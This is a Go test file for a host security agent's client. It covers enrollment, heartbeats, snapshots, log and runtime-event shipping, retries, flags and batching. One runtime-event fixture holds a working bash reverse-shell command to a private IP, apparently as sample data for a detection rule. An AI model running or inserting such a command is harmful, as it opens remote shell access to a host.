package main

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/collectors"
	"github.com/lilfrogdev/vulnfrog/internal/config"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/models"
)

type capturedRequest struct {
	method string
	path   string
	header http.Header
	body   []byte
}

func captureServer(t *testing.T, status int, response any) (*httptest.Server, <-chan capturedRequest) {
	t.Helper()
	requests := make(chan capturedRequest, 1)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		raw, err := io.ReadAll(r.Body)
		if err != nil {
			t.Errorf("read request body: %v", err)
		}
		requests <- capturedRequest{
			method: r.Method,
			path:   r.URL.Path,
			header: r.Header.Clone(),
			body:   raw,
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(status)
		if response != nil {
			if err := json.NewEncoder(w).Encode(response); err != nil {
				t.Errorf("encode response: %v", err)
			}
		}
	}))
	t.Cleanup(srv.Close)
	return srv, requests
}

func TestClientEnroll(t *testing.T) {
	want := EnrollResponse{HostID: "host-1", AgentToken: "agent-token-1", WorkspaceID: "ws-1"}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "", false)

	req := EnrollRequest{
		EnrollmentToken: "enroll-1",
		Hostname:        "web-01",
		OS:              "linux",
		Distro:          "debian",
		DistroVersion:   "12",
		Kernel:          "6.1.0",
		Arch:            "amd64",
		AgentVersion:    "0.1.0",
		IPs:             []string{"10.0.0.5"},
		Tags:            map[string]string{"env": "prod"},
	}
	got, err := client.Enroll(context.Background(), req)
	if err != nil {
		t.Fatalf("Enroll() error = %v", err)
	}
	if got != want {
		t.Fatalf("Enroll() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.method != http.MethodPost {
		t.Errorf("method = %s, want POST", captured.method)
	}
	if captured.path != "/api/v1/ingest/enroll" {
		t.Errorf("path = %s, want /api/v1/ingest/enroll", captured.path)
	}
	if ct := captured.header.Get("Content-Type"); ct != "application/json" {
		t.Errorf("Content-Type = %q, want application/json", ct)
	}
	if auth := captured.header.Get("Authorization"); auth != "" {
		t.Errorf("Authorization = %q, want empty", auth)
	}

	var sent EnrollRequest
	if err := json.Unmarshal(captured.body, &sent); err != nil {
		t.Fatalf("decode request: %v", err)
	}
	if !reflect.DeepEqual(sent, req) {
		t.Fatalf("sent request = %+v, want %+v", sent, req)
	}
}

func TestClientHeartbeat(t *testing.T) {
	want := HeartbeatResponse{OK: true, HostID: "host-1", Status: "online"}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := HeartbeatRequest{AgentVersion: "0.1.0", UptimeSeconds: 42}
	got, err := client.Heartbeat(context.Background(), req)
	if err != nil {
		t.Fatalf("Heartbeat() error = %v", err)
	}
	if got != want {
		t.Fatalf("Heartbeat() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.path != "/api/v1/ingest/heartbeat" {
		t.Errorf("path = %s, want /api/v1/ingest/heartbeat", captured.path)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}
	var sent HeartbeatRequest
	if err := json.Unmarshal(captured.body, &sent); err != nil {
		t.Fatalf("decode request: %v", err)
	}
	if sent != req {
		t.Fatalf("sent request = %+v, want %+v", sent, req)
	}
}

func TestClientSubmitSnapshot(t *testing.T) {
	collectedAt := time.Date(2026, 12, 5, 18, 0, 0, 0, time.UTC)
	want := SnapshotResponse{
		SnapshotID:    "snap-1",
		HostID:        "host-1",
		PostureScore:  80,
		FindingCounts: models.SeverityCounts{Critical: 1, High: 2, Medium: 3, Low: 4, Info: 5},
		DriftCount:    2,
	}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := SnapshotRequest{
		CollectedAt: collectedAt,
		Facts: models.SnapshotFacts{
			Host:     models.HostMetadata{Hostname: "web-01", OS: "linux"},
			Ports:    []models.ListeningSocket{{Port: 22, Protocol: "tcp"}},
			Packages: []models.PackageInfo{},
		},
		Tags: map[string]string{"env": "prod"},
	}
	got, err := client.SubmitSnapshot(context.Background(), req)
	if err != nil {
		t.Fatalf("SubmitSnapshot() error = %v", err)
	}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("SubmitSnapshot() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.path != "/api/v1/ingest/snapshot" {
		t.Errorf("path = %s, want /api/v1/ingest/snapshot", captured.path)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}
	var sent SnapshotRequest
	if err := json.Unmarshal(captured.body, &sent); err != nil {
		t.Fatalf("decode request: %v", err)
	}
	if !sent.CollectedAt.Equal(req.CollectedAt) {
		t.Errorf("CollectedAt = %v, want %v", sent.CollectedAt, req.CollectedAt)
	}
	if !reflect.DeepEqual(sent.Facts, req.Facts) {
		t.Errorf("Facts = %+v, want %+v", sent.Facts, req.Facts)
	}
	if !reflect.DeepEqual(sent.Tags, req.Tags) {
		t.Errorf("Tags = %+v, want %+v", sent.Tags, req.Tags)
	}
}

func TestClientErrors(t *testing.T) {
	tests := []struct {
		name   string
		status int
		call   func(*Client) error
	}{
		{
			name:   "enroll 401",
			status: http.StatusUnauthorized,
			call: func(c *Client) error {
				_, err := c.Enroll(context.Background(), EnrollRequest{})
				return err
			},
		},
		{
			name:   "heartbeat 401",
			status: http.StatusUnauthorized,
			call: func(c *Client) error {
				_, err := c.Heartbeat(context.Background(), HeartbeatRequest{})
				return err
			},
		},
		{
			name:   "heartbeat 500",
			status: http.StatusInternalServerError,
			call: func(c *Client) error {
				_, err := c.Heartbeat(context.Background(), HeartbeatRequest{})
				return err
			},
		},
		{
			name:   "snapshot 401",
			status: http.StatusUnauthorized,
			call: func(c *Client) error {
				_, err := c.SubmitSnapshot(context.Background(), SnapshotRequest{})
				return err
			},
		},
		{
			name:   "snapshot 500",
			status: http.StatusInternalServerError,
			call: func(c *Client) error {
				_, err := c.SubmitSnapshot(context.Background(), SnapshotRequest{})
				return err
			},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			srv, _ := captureServer(t, tc.status, map[string]string{"error": "boom"})
			err := tc.call(NewClient(srv.URL, "secret-token", false))
			if err == nil {
				t.Fatal("error = nil, want failure")
			}
			if !strings.Contains(err.Error(), strconv.Itoa(tc.status)) {
				t.Errorf("error = %q, want status %d", err, tc.status)
			}
			if !strings.Contains(err.Error(), "boom") {
				t.Errorf("error = %q, want response body", err)
			}
		})
	}
}

func TestClientRequiresToken(t *testing.T) {
	client := NewClient("http://127.0.0.1:1", "", false)
	if _, err := client.Heartbeat(context.Background(), HeartbeatRequest{}); err == nil {
		t.Fatal("Heartbeat() error = nil, want missing token error")
	}
	if _, err := client.SubmitSnapshot(context.Background(), SnapshotRequest{}); err == nil {
		t.Fatal("SubmitSnapshot() error = nil, want missing token error")
	}
}

func TestAgentTokenStateRoundTrip(t *testing.T) {
	path := filepath.Join(t.TempDir(), "nested", "agent.token")
	if err := saveAgentToken(path, "token-123"); err != nil {
		t.Fatalf("saveAgentToken() error = %v", err)
	}

	info, err := os.Stat(path)
	if err != nil {
		t.Fatalf("stat token file: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Errorf("token file mode = %o, want 600", perm)
	}

	got, err := loadAgentToken(path)
	if err != nil {
		t.Fatalf("loadAgentToken() error = %v", err)
	}
	if got != "token-123" {
		t.Errorf("loadAgentToken() = %q, want token-123", got)
	}
}

func TestLoadAgentTokenMissing(t *testing.T) {
	got, err := loadAgentToken(filepath.Join(t.TempDir(), "missing.token"))
	if err != nil {
		t.Fatalf("loadAgentToken() error = %v", err)
	}
	if got != "" {
		t.Errorf("loadAgentToken() = %q, want empty", got)
	}
}

func TestWithRetryDoesNotRetry4xx(t *testing.T) {
	var calls int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&calls, 1)
		w.WriteHeader(http.StatusUnauthorized)
		_, _ = w.Write([]byte(`{"error":"boom"}`))
	}))
	defer srv.Close()

	client := NewClient(srv.URL, "secret-token", false)
	err := withRetry(context.Background(), func() error {
		_, err := client.Heartbeat(context.Background(), HeartbeatRequest{})
		return err
	})
	if err == nil {
		t.Fatal("withRetry() error = nil, want 4xx failure")
	}
	if got := atomic.LoadInt32(&calls); got != 1 {
		t.Fatalf("server calls = %d, want 1 (no 4xx retries)", got)
	}
	var statusErr *apiStatusError
	if !errors.As(err, &statusErr) || statusErr.StatusCode != http.StatusUnauthorized {
		t.Fatalf("error = %v, want *apiStatusError with status 401", err)
	}
	if isRetryable(err) {
		t.Error("isRetryable(4xx) = true, want false")
	}
}

type roundTripperFunc func(*http.Request) (*http.Response, error)

func (f roundTripperFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

func TestShouldRunFullInventory(t *testing.T) {
	now := time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC)
	hour := time.Hour

	cases := []struct {
		name     string
		lastFull time.Time
		interval time.Duration
		prevHash string
		currHash string
		want     bool
	}{
		{"never scanned", time.Time{}, hour, "", "hash-a", true},
		{"interval elapsed", now.Add(-hour), hour, "hash-a", "hash-a", true},
		{"interval not elapsed", now.Add(-time.Minute), hour, "hash-a", "hash-a", false},
		{"package database changed", now.Add(-time.Minute), hour, "hash-a", "hash-b", true},
		{"package database appeared", now.Add(-time.Minute), hour, "", "hash-a", true},
		{"package database missing", now.Add(-time.Minute), hour, "hash-a", "", false},
		{"both missing", now.Add(-time.Minute), hour, "", "", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := shouldRunFullInventory(now, tc.lastFull, tc.interval, tc.prevHash, tc.currHash); got != tc.want {
				t.Fatalf("shouldRunFullInventory() = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestSnapshotRequestJSONModeAndHash(t *testing.T) {
	req := SnapshotRequest{
		CollectedAt:   time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC),
		Facts:         models.SnapshotFacts{Host: models.HostMetadata{Hostname: "web-01"}},
		Tags:          map[string]string{"env": "prod"},
		SnapshotMode:  models.SnapshotModeFast,
		InventoryHash: "0123456789abcdef01234567",
	}
	raw, err := json.Marshal(req)
	if err != nil {
		t.Fatalf("marshal: %v", err)
	}
	if !strings.Contains(string(raw), `"snapshot_mode":"fast"`) {
		t.Errorf("json missing snapshot_mode: %s", raw)
	}
	if !strings.Contains(string(raw), `"inventory_hash":"0123456789abcdef01234567"`) {
		t.Errorf("json missing inventory_hash: %s", raw)
	}

	var decoded SnapshotRequest
	if err := json.Unmarshal(raw, &decoded); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if decoded.SnapshotMode != models.SnapshotModeFast || decoded.InventoryHash != req.InventoryHash {
		t.Fatalf("decoded mode/hash = %q/%q, want %q/%q",
			decoded.SnapshotMode, decoded.InventoryHash, req.SnapshotMode, req.InventoryHash)
	}

	empty, err := json.Marshal(SnapshotRequest{})
	if err != nil {
		t.Fatalf("marshal empty: %v", err)
	}
	if strings.Contains(string(empty), "snapshot_mode") || strings.Contains(string(empty), "inventory_hash") {
		t.Errorf("omitempty fields leaked: %s", empty)
	}
}

func TestNewClientHandlesNonTransportDefault(t *testing.T) {
	original := http.DefaultTransport
	http.DefaultTransport = roundTripperFunc(func(*http.Request) (*http.Response, error) {
		return nil, errors.New("stub transport")
	})
	t.Cleanup(func() { http.DefaultTransport = original })

	client := NewClient("http://example.test", "token", true)
	transport, ok := client.HTTP.Transport.(*http.Transport)
	if !ok {
		t.Fatalf("transport = %T, want *http.Transport", client.HTTP.Transport)
	}
	if transport.TLSClientConfig == nil || !transport.TLSClientConfig.InsecureSkipVerify {
		t.Error("insecure TLS config not applied to cloned transport")
	}
}

func TestClientSubmitLogs(t *testing.T) {
	want := LogsResponse{Accepted: 1, FindingsCreated: 1}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := LogsRequest{Events: []models.SecurityLogEvent{{
		Timestamp: time.Date(2026, 12, 6, 12, 0, 0, 0, time.UTC),
		Source:    "auth",
		Category:  "ssh_failed",
		Severity:  models.SeverityMedium,
		Actor:     "bob",
		SrcIP:     "10.0.0.9",
		Message:   "Failed password for invalid user bob from 10.0.0.9 port 2222 ssh2",
	}}}
	got, err := client.SubmitLogs(context.Background(), req)
	if err != nil {
		t.Fatalf("SubmitLogs() error = %v", err)
	}
	if got != want {
		t.Fatalf("SubmitLogs() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.method != http.MethodPost {
		t.Errorf("method = %s, want POST", captured.method)
	}
	if captured.path != "/api/v1/agent/logs" {
		t.Errorf("path = %s, want /api/v1/agent/logs", captured.path)
	}
	if ct := captured.header.Get("Content-Type"); ct != "application/json" {
		t.Errorf("Content-Type = %q, want application/json", ct)
	}
	if ce := captured.header.Get("Content-Encoding"); ce != "gzip" {
		t.Errorf("Content-Encoding = %q, want gzip", ce)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}

	zr, err := gzip.NewReader(bytes.NewReader(captured.body))
	if err != nil {
		t.Fatalf("gzip.NewReader: %v", err)
	}
	raw, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("read gzip body: %v", err)
	}
	var sent LogsRequest
	if err := json.Unmarshal(raw, &sent); err != nil {
		t.Fatalf("decode gzip body: %v", err)
	}
	if !reflect.DeepEqual(sent, req) {
		t.Fatalf("sent request = %+v, want %+v", sent, req)
	}
}

func TestClientSubmitLogsRequiresToken(t *testing.T) {
	client := NewClient("http://127.0.0.1:1", "", false)
	if _, err := client.SubmitLogs(context.Background(), LogsRequest{}); err == nil {
		t.Fatal("SubmitLogs() error = nil, want missing token error")
	}
}

const testAuthLine = "Dec  6 12:00:00 web-01 sshd[123]: Failed password for invalid user bob from 10.0.0.9 port 2222 ssh2\n"

func testLogOptions(t *testing.T) (collectors.LogCollectorOptions, string) {
	t.Helper()
	dir := t.TempDir()
	authPath := filepath.Join(dir, "auth.log")
	if err := os.WriteFile(authPath, []byte(testAuthLine), 0o600); err != nil {
		t.Fatalf("write auth log: %v", err)
	}
	cursorPath := filepath.Join(dir, "logs.cursor.json")
	missing := filepath.Join(dir, "missing.log")
	return collectors.LogCollectorOptions{
		CursorPath:    cursorPath,
		AuthLogPaths:  []string{authPath},
		AuditLogPaths: []string{missing},
		FirewallPaths: []string{missing},
	}, cursorPath
}

func TestCollectAndShipLogsPersistsCursorOnSuccess(t *testing.T) {
	opts, cursorPath := testLogOptions(t)
	var submissions int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&submissions, 1)
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(LogsResponse{Accepted: 1})
	}))
	defer srv.Close()
	client := NewClient(srv.URL, "secret-token", false)

	if err := collectAndShipLogs(context.Background(), config.DefaultAgentConfig(), client, opts); err != nil {
		t.Fatalf("collectAndShipLogs() error = %v", err)
	}
	if got := atomic.LoadInt32(&submissions); got != 1 {
		t.Fatalf("submissions = %d, want 1", got)
	}

	cursor, err := collectors.LoadLogCursor(cursorPath)
	if err != nil {
		t.Fatalf("LoadLogCursor() error = %v", err)
	}
	entry, ok := cursor.Files[opts.AuthLogPaths[0]]
	if !ok || entry.Offset <= 0 {
		t.Fatalf("cursor entry = %+v, want positive offset for %s", entry, opts.AuthLogPaths[0])
	}

	if err := collectAndShipLogs(context.Background(), config.DefaultAgentConfig(), client, opts); err != nil {
		t.Fatalf("second collectAndShipLogs() error = %v", err)
	}
	if got := atomic.LoadInt32(&submissions); got != 1 {
		t.Fatalf("submissions after consumed cursor = %d, want 1", got)
	}
}

func TestCollectAndShipLogsKeepsCursorOnServerError(t *testing.T) {
	opts, cursorPath := testLogOptions(t)
	var submissions int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&submissions, 1)
		w.WriteHeader(http.StatusInternalServerError)
		_, _ = w.Write([]byte(`{"error":"boom"}`))
	}))
	defer srv.Close()
	client := NewClient(srv.URL, "secret-token", false)

	ctx, cancel := context.WithTimeout(context.Background(), 200*time.Millisecond)
	defer cancel()
	if err := collectAndShipLogs(ctx, config.DefaultAgentConfig(), client, opts); err == nil {
		t.Fatal("collectAndShipLogs() error = nil, want HTTP 500 failure")
	}
	if got := atomic.LoadInt32(&submissions); got == 0 {
		t.Fatal("server received no submissions, want at least one attempt")
	}
	if _, err := os.Stat(cursorPath); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("cursor file err = %v, want not-exist (events must be retried)", err)
	}

	// Cursor must remain empty so the next tick re-reads and re-ships the events.
	cursor, err := collectors.LoadLogCursor(cursorPath)
	if err != nil {
		t.Fatalf("LoadLogCursor() error = %v", err)
	}
	if len(cursor.Files) != 0 {
		t.Fatalf("cursor files = %+v, want empty", cursor.Files)
	}
}

func TestRunFlagsOptIn(t *testing.T) {
	fs, rv := newRunFlagSet()
	if err := fs.Parse(nil); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.LogsInterval = 0
	rv.apply(fs, &cfg)
	if cfg.LogsEnabled {
		t.Error("LogsEnabled = true by default, want false")
	}
	if cfg.LogsInterval != time.Minute {
		t.Errorf("LogsInterval = %s, want 1m", cfg.LogsInterval)
	}
	wantCursor := filepath.Join(filepath.Dir(defaultStateFile), "logs.cursor.json")
	if cfg.LogCursorFile != wantCursor {
		t.Errorf("LogCursorFile = %q, want %q", cfg.LogCursorFile, wantCursor)
	}

	fs2, rv2 := newRunFlagSet()
	err := fs2.Parse([]string{
		"--enable-logs",
		"--fim-paths", "/etc/app.conf,/opt/app.conf",
		"--logs-interval", "5s",
		"--log-cursor", "/tmp/cursor.json",
		"--state-file", "/tmp/state.token",
	})
	if err != nil {
		t.Fatalf("parse opt-in flags: %v", err)
	}
	cfg2 := config.DefaultAgentConfig()
	rv2.apply(fs2, &cfg2)
	if !cfg2.LogsEnabled {
		t.Error("LogsEnabled = false after --enable-logs, want true")
	}
	if cfg2.LogsInterval != 5*time.Second {
		t.Errorf("LogsInterval = %s, want 5s", cfg2.LogsInterval)
	}
	if cfg2.LogCursorFile != "/tmp/cursor.json" {
		t.Errorf("LogCursorFile = %q, want /tmp/cursor.json", cfg2.LogCursorFile)
	}
	if want := []string{"/etc/app.conf", "/opt/app.conf"}; !reflect.DeepEqual(cfg2.FIMPaths, want) {
		t.Errorf("FIMPaths = %v, want %v", cfg2.FIMPaths, want)
	}
}

func TestRunFlagsPreserveConfigWhenUnset(t *testing.T) {
	fs, rv := newRunFlagSet()
	if err := fs.Parse([]string{"--state-file", ""}); err != nil {
		t.Fatalf("parse: %v", err)
	}
	cfg := config.DefaultAgentConfig()
	cfg.FIMPaths = []string{"/etc/from-config"}
	cfg.LogsEnabled = true
	cfg.LogCursorFile = "/var/lib/vulnfrog/configured.cursor.json"
	rv.apply(fs, &cfg)
	if !reflect.DeepEqual(cfg.FIMPaths, []string{"/etc/from-config"}) {
		t.Errorf("FIMPaths = %v, want config value preserved", cfg.FIMPaths)
	}
	if !cfg.LogsEnabled {
		t.Error("LogsEnabled = false, want config value preserved")
	}
	if cfg.LogCursorFile != "/var/lib/vulnfrog/configured.cursor.json" {
		t.Errorf("LogCursorFile = %q, want config value preserved", cfg.LogCursorFile)
	}
}

func testRuntimeEvents() []models.RuntimeEvent {
	return []models.RuntimeEvent{
		{
			Timestamp: time.Date(2026, 12, 7, 1, 2, 3, 0, time.UTC),
			Kind:      models.RuntimeKindExec,
			Severity:  models.SeverityHigh,
			RuleID:    "runtime-reverse-shell",
			PID:       4242,
			PPID:      1,
			UID:       0,
			Comm:      "bash",
			Exe:       "/bin/bash",
			Args:      "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1",
		},
		{
			Timestamp: time.Date(2026, 12, 7, 1, 2, 4, 0, time.UTC),
			Kind:      models.RuntimeKindNetConnect,
			Severity:  models.SeverityMedium,
			PID:       4243,
			Comm:      "curl",
			DestIP:    "10.0.0.9",
			DestPort:  4444,
		},
	}
}

func TestClientSubmitRuntimeEvents(t *testing.T) {
	want := RuntimeResponse{Accepted: 2, FindingsCreated: 1}
	srv, requests := captureServer(t, http.StatusOK, want)
	client := NewClient(srv.URL, "secret-token", false)

	req := RuntimeRequest{Events: testRuntimeEvents()}
	got, err := client.SubmitRuntimeEvents(context.Background(), req)
	if err != nil {
		t.Fatalf("SubmitRuntimeEvents() error = %v", err)
	}
	if got != want {
		t.Fatalf("SubmitRuntimeEvents() = %+v, want %+v", got, want)
	}

	captured := <-requests
	if captured.method != http.MethodPost {
		t.Errorf("method = %s, want POST", captured.method)
	}
	if captured.path != runtimePath {
		t.Errorf("path = %s, want %s", captured.path, runtimePath)
	}
	if ct := captured.header.Get("Content-Type"); ct != "application/json" {
		t.Errorf("Content-Type = %q, want application/json", ct)
	}
	if ce := captured.header.Get("Content-Encoding"); ce != "gzip" {
		t.Errorf("Content-Encoding = %q, want gzip", ce)
	}
	if auth := captured.header.Get("Authorization"); auth != "Bearer secret-token" {
		t.Errorf("Authorization = %q, want Bearer secret-token", auth)
	}

	zr, err := gzip.NewReader(bytes.NewReader(captured.body))
	if err != nil {
		t.Fatalf("gzip.NewReader: %v", err)
	}
	raw, err := io.ReadAll(zr)
	if err != nil {
		t.Fatalf("read gzip body: %v", err)
	}
	var sent RuntimeRequest
	if err := json.Unmarshal(raw, &sent); err != nil {
		t.Fatalf("decode gzip body: %v", err)
	}
	if !reflect.DeepEqual(sent, req) {
		t.Fatalf("sent request = %+v, want %+v", sent, req)
	}
}

func TestShipRuntimeEventsRequeuesOnHubFailure(t *testing.T) {
	events := testRuntimeEvents()
	var fail int32 = 1
	var shipped int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if atomic.LoadInt32(&fail) == 1 {
			w.WriteHeader(http.StatusUnauthorized)
			_, _ = w.Write([]byte(`{"error":"unauthorized"}`))
			return
		}
		zr, err := gzip.NewReader(r.Body)
		if err != nil {
			t.Errorf("gzip.NewReader: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		defer zr.Close()
		raw, err := io.ReadAll(zr)
		if err != nil {
			t.Errorf("read gzip body: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		var req RuntimeRequest
		if err := json.Unmarshal(raw, &req); err != nil {
			t.Errorf("decode gzip body: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		atomic.AddInt32(&shipped, int32(len(req.Events)))
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
	}))
	defer srv.Close()

	client := NewClient(srv.URL, "secret-token", false)
	sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 100})
	for _, evt := range events {
		sensor.Enqueue(evt)
	}

	if err := shipRuntimeEvents(context.Background(), sensor, client); err == nil {
		t.Fatal("shipRuntimeEvents() error = nil, want hub failure")
	}
	atomic.StoreInt32(&fail, 0)
	if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
		t.Fatalf("retry shipRuntimeEvents() error = %v", err)
	}
	if got := atomic.LoadInt32(&shipped); got != int32(len(events)) {
		t.Fatalf("shipped %d events after retry, want %d", got, len(events))
	}
	if got := sensor.DrainEvents(); len(got) != 0 {
		t.Fatalf("sensor still buffered %d events after retry", len(got))
	}
}

func TestClientSubmitRuntimeEventsRequiresToken(t *testing.T) {
	client := NewClient("http://127.0.0.1:1", "", false)
	if _, err := client.SubmitRuntimeEvents(context.Background(), RuntimeRequest{}); err == nil {
		t.Fatal("SubmitRuntimeEvents() error = nil, want missing token error")
	}
}

func TestRunFlagsRuntimeSensorOptIn(t *testing.T) {
	fs, rv := newRunFlagSet()
	if err := fs.Parse(nil); err != nil {
		t.Fatalf("parse: %v", err)
	}
	if *rv.runtimeInterval != 30*time.Second {
		t.Errorf("runtime-interval default = %s, want 30s", *rv.runtimeInterval)
	}
	cfg := config.DefaultAgentConfig()
	cfg.RuntimeInterval = 0
	rv.apply(fs, &cfg)
	if cfg.EBPFEnabled {
		t.Error("EBPFEnabled = true by default, want false")
	}
	if cfg.RuntimeInterval != 30*time.Second {
		t.Errorf("RuntimeInterval = %s, want 30s fallback", cfg.RuntimeInterval)
	}

	fs2, rv2 := newRunFlagSet()
	if err := fs2.Parse([]string{"--enable-ebpf", "--runtime-interval", "15s"}); err != nil {
		t.Fatalf("parse opt-in flags: %v", err)
	}
	cfg2 := config.DefaultAgentConfig()
	rv2.apply(fs2, &cfg2)
	if !cfg2.EBPFEnabled {
		t.Error("EBPFEnabled = false after --enable-ebpf, want true")
	}
	if cfg2.RuntimeInterval != 15*time.Second {
		t.Errorf("RuntimeInterval = %s, want 15s", cfg2.RuntimeInterval)
	}
}

func TestShipRuntimeEvents(t *testing.T) {
	events := testRuntimeEvents()

	t.Run("ships and drains buffered events", func(t *testing.T) {
		srv, requests := captureServer(t, http.StatusOK, RuntimeResponse{Accepted: len(events)})
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{})
		for _, evt := range events {
			sensor.Enqueue(evt)
		}

		if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
			t.Fatalf("shipRuntimeEvents() error = %v", err)
		}

		captured := <-requests
		if captured.path != runtimePath {
			t.Errorf("path = %s, want %s", captured.path, runtimePath)
		}
		if ce := captured.header.Get("Content-Encoding"); ce != "gzip" {
			t.Errorf("Content-Encoding = %q, want gzip", ce)
		}
		zr, err := gzip.NewReader(bytes.NewReader(captured.body))
		if err != nil {
			t.Fatalf("gzip.NewReader: %v", err)
		}
		raw, err := io.ReadAll(zr)
		if err != nil {
			t.Fatalf("read gzip body: %v", err)
		}
		var sent RuntimeRequest
		if err := json.Unmarshal(raw, &sent); err != nil {
			t.Fatalf("decode gzip body: %v", err)
		}
		if !reflect.DeepEqual(sent.Events, events) {
			t.Fatalf("sent events = %+v, want %+v", sent.Events, events)
		}
		if got := sensor.DrainEvents(); len(got) != 0 {
			t.Errorf("sensor still buffered %d events after ship", len(got))
		}
	})

	t.Run("no-op when empty", func(t *testing.T) {
		var requests int32
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			atomic.AddInt32(&requests, 1)
			w.WriteHeader(http.StatusOK)
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{})

		if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
			t.Fatalf("shipRuntimeEvents() error = %v", err)
		}
		if got := atomic.LoadInt32(&requests); got != 0 {
			t.Errorf("submissions = %d, want 0", got)
		}
	})

	t.Run("batches up to 500 events", func(t *testing.T) {
		var mu sync.Mutex
		var sizes []int
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			zr, err := gzip.NewReader(r.Body)
			if err != nil {
				t.Errorf("gzip.NewReader: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			defer zr.Close()
			raw, err := io.ReadAll(zr)
			if err != nil {
				t.Errorf("read gzip body: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			var req RuntimeRequest
			if err := json.Unmarshal(raw, &req); err != nil {
				t.Errorf("decode gzip body: %v", err)
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			mu.Lock()
			sizes = append(sizes, len(req.Events))
			mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 2000})
		for i := 0; i < 1205; i++ {
			sensor.Enqueue(models.RuntimeEvent{PID: uint32(i + 1)})
		}

		if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
			t.Fatalf("shipRuntimeEvents() error = %v", err)
		}
		mu.Lock()
		got := append([]int(nil), sizes...)
		mu.Unlock()
		if want := []int{500, 500, 205}; !reflect.DeepEqual(got, want) {
			t.Fatalf("batch sizes = %v, want %v", got, want)
		}
	})
}
